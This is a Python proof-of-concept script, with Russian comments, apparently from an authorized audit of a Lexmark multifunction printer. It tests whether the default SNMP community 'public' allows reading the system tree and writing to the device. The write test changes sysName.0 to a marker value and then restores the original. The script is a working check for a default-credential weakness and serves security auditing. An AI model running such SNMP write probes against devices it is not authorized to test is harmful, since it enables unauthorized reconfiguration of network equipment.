"""03: SNMP v2c — подтверждение дефолта read+write community 'public' (08 § 2.4).

Шаги: GET system -> walk system -> probe ветки Lexmark .2699 (ожидаем исключение)
-> SET sysName.0 (запись и немедленный возврат исходного значения).
Изменяемый объект: только sysName, значение возвращается как было.
"""
import sys

sys.path.insert(0, str(__import__("pathlib").Path(__file__).parent))
import snmp_lib
from poc_common import log, run_dir, save, target

SYS = "1.3.6.1.2.1.1"
SYSNAME = SYS + ".5.0"
LEXMARK = "1.3.6.1.4.1.2699"


def main():
    ip = target()
    out = run_dir("snmp")
    report = []

    try:
        _, err, vbs = snmp_lib.get(ip, "public", [SYS + ".1.0", SYS + ".2.0"])
    except snmp_lib.SnmpError as e:
        log(f"[x] SNMP не ответил на community 'public': {e}")
        log("[i] дефолт не подтверждён (служба выключена или community изменён) — это хорошо")
        return
    sysdescr = snmp_lib.s(vbs[0][2])
    log(f"[✓] READ доступен с community 'public'")
    log(f"    sysDescr: {sysdescr[:160]}")
    report.append(f"sysDescr={sysdescr}")

    rows = snmp_lib.walk(ip, "public", SYS)
    for oid, tag, val in rows:
        line = f"{oid} = {snmp_lib.s(val)[:120]}"
        log(f"    {line}")
        report.append(line)
    save(out, "system_tree.txt", "\n".join(report))

    lex = snmp_lib.walk(ip, "public", LEXMARK, max_rows=8)
    if lex:
        log(f"[!] ветка Lexmark {LEXMARK} читается ({len(lex)} строк) — исключение view НЕ активно")
        save(out, "lexmark_branch.txt", "\n".join(o for o, _, _ in lex))
    else:
        log(f"[i] ветка Lexmark {LEXMARK} пуста — соответствует исключению в view all")

    # WRITE-тест: читаем sysName.0, пишем обратно то же значение + суффикс, читаем, восстанавливаем
    _, err, vbs = snmp_lib.get(ip, "public", [SYSNAME])
    original = vbs[0][2] if not err else b""
    marker = (original.decode("latin-1") or "lexmark-audit") + "-audit"
    try:
        pdu_tag, err, _ = snmp_lib.setv(ip, "public", SYSNAME, 0x04, marker.encode())
    except snmp_lib.SnmpError as e:
        log(f"[x] SET не выполнен (таймаут/ошибка): {e}")
        err = None
    if err == 0:
        _, _, vbs2 = snmp_lib.get(ip, "public", [SYSNAME])
        got = snmp_lib.s(vbs2[0][2])
        write_ok = got == marker
        log(f"[{'!' if write_ok else '?'}] SET принят: sysName теперь {got!r} -> "
            + ("WRITE-ДОСТУП ПОДТВЕРЖДЁН (community public)" if write_ok else "результат не совпал"))
        pdu_tag, rerr, _ = snmp_lib.setv(ip, "public", SYSNAME, 0x04, original or b"MFP")
        log(f"[✓] восстановление sysName: {'успешно' if rerr == 0 else f'код {rerr}'}")
        save(out, "verdict.txt", f"write_access={write_ok}\nmarker={marker}\nsysdescr={sysdescr}\n")
    elif err is None:
        log("[i] SET не дошёл — проверьте, что порт 161 открыт")
    else:
        log(f"[i] SET отклонён агентом (error-status={err}: 2=noSuchName, 10=notWritable, 13=authorizationError)")
        log("[i] запись запрещена конфигурацией — дефолт v1setallowed=1 переопределён")


if __name__ == "__main__":
    main()
